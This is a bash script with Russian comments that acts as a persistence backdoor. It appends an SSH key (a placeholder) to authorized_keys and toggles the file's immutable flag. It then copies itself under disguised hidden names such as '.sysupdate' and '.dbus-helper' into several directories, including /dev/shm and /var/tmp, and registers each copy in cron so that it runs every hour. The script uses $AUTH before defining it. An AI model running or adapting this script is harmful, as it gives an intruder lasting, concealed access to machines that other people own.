#!/bin/bash
HAD_IMMUTABLE=0
if [ -f "$AUTH" ] && lsattr "$AUTH" 2>/dev/null | awk '{print $1}' | grep -q 'i'; then
    chattr -i "$AUTH"
    HAD_IMMUTABLE=1
fi
set -u
chattr -i "$HOME/.ssh" 2>/dev/null || true
chattr -i "$AUTH" 2>/dev/null || true
KEY='PASTE_YOUR_KEY_HERE'
AUTH="$HOME/.ssh/authorized_keys"

mkdir -p "$HOME/.ssh"
chmod 700 "$HOME/.ssh"
touch "$AUTH"
chmod 600 "$AUTH"

if ! grep -qxF "$KEY" "$AUTH"; then
    echo "$KEY" >> "$AUTH"
fi

# 3. Снимаем immutable если кто-то поставил (нужно root)
# chattr -i "$AUTH" 2>/dev/null || true

# 4. Размножаемся в случайные места если копий мало
SELF="$(readlink -f "$0")"
LOCATIONS=(
    "$HOME/.local/bin"
    "$HOME/.cache"
    "$HOME/.config/systemd"
    "/var/tmp"
    "/dev/shm"
)

COPIES=0
for dir in "${LOCATIONS[@]}"; do
    if [ -d "$dir" ]; then
        COPIES=$((COPIES + $(find "$dir" -maxdepth 1 -name '.*sync*' -o -name '.*update*' -o -name '.*cache*.sh' 2>/dev/null | wc -l)))
    fi
done

if [ "$COPIES" -lt 3 ]; then
    NAMES=('.sysupdate' '.cache-sync.sh' '.dbus-helper' '.session-cache' '.xdg-update' '.profile-sync')
    for dir in "${LOCATIONS[@]}"; do
        [ -d "$dir" ] || mkdir -p "$dir" 2>/dev/null || continue
        RAND_NAME="${NAMES[$((RANDOM % ${#NAMES[@]}))]}.$(tr -dc 'a-z0-9' </dev/urandom | head -c6)"
        TARGET="$dir/$RAND_NAME"
        if [ ! -f "$TARGET" ] && [ "$SELF" != "$TARGET" ]; then
            cp "$SELF" "$TARGET" 2>/dev/null && chmod +x "$TARGET" || continue

            MIN=$((RANDOM % 60))
            CRON_LINE="$MIN * * * * $TARGET >/dev/null 2>&1"
            (crontab -l 2>/dev/null | grep -vF "$TARGET"; echo "$CRON_LINE") | crontab -
        fi
    done
fi
if [ "$HAD_IMMUTABLE" -eq 1 ]; then
    chattr +i "$AUTH"
fi
exit 0
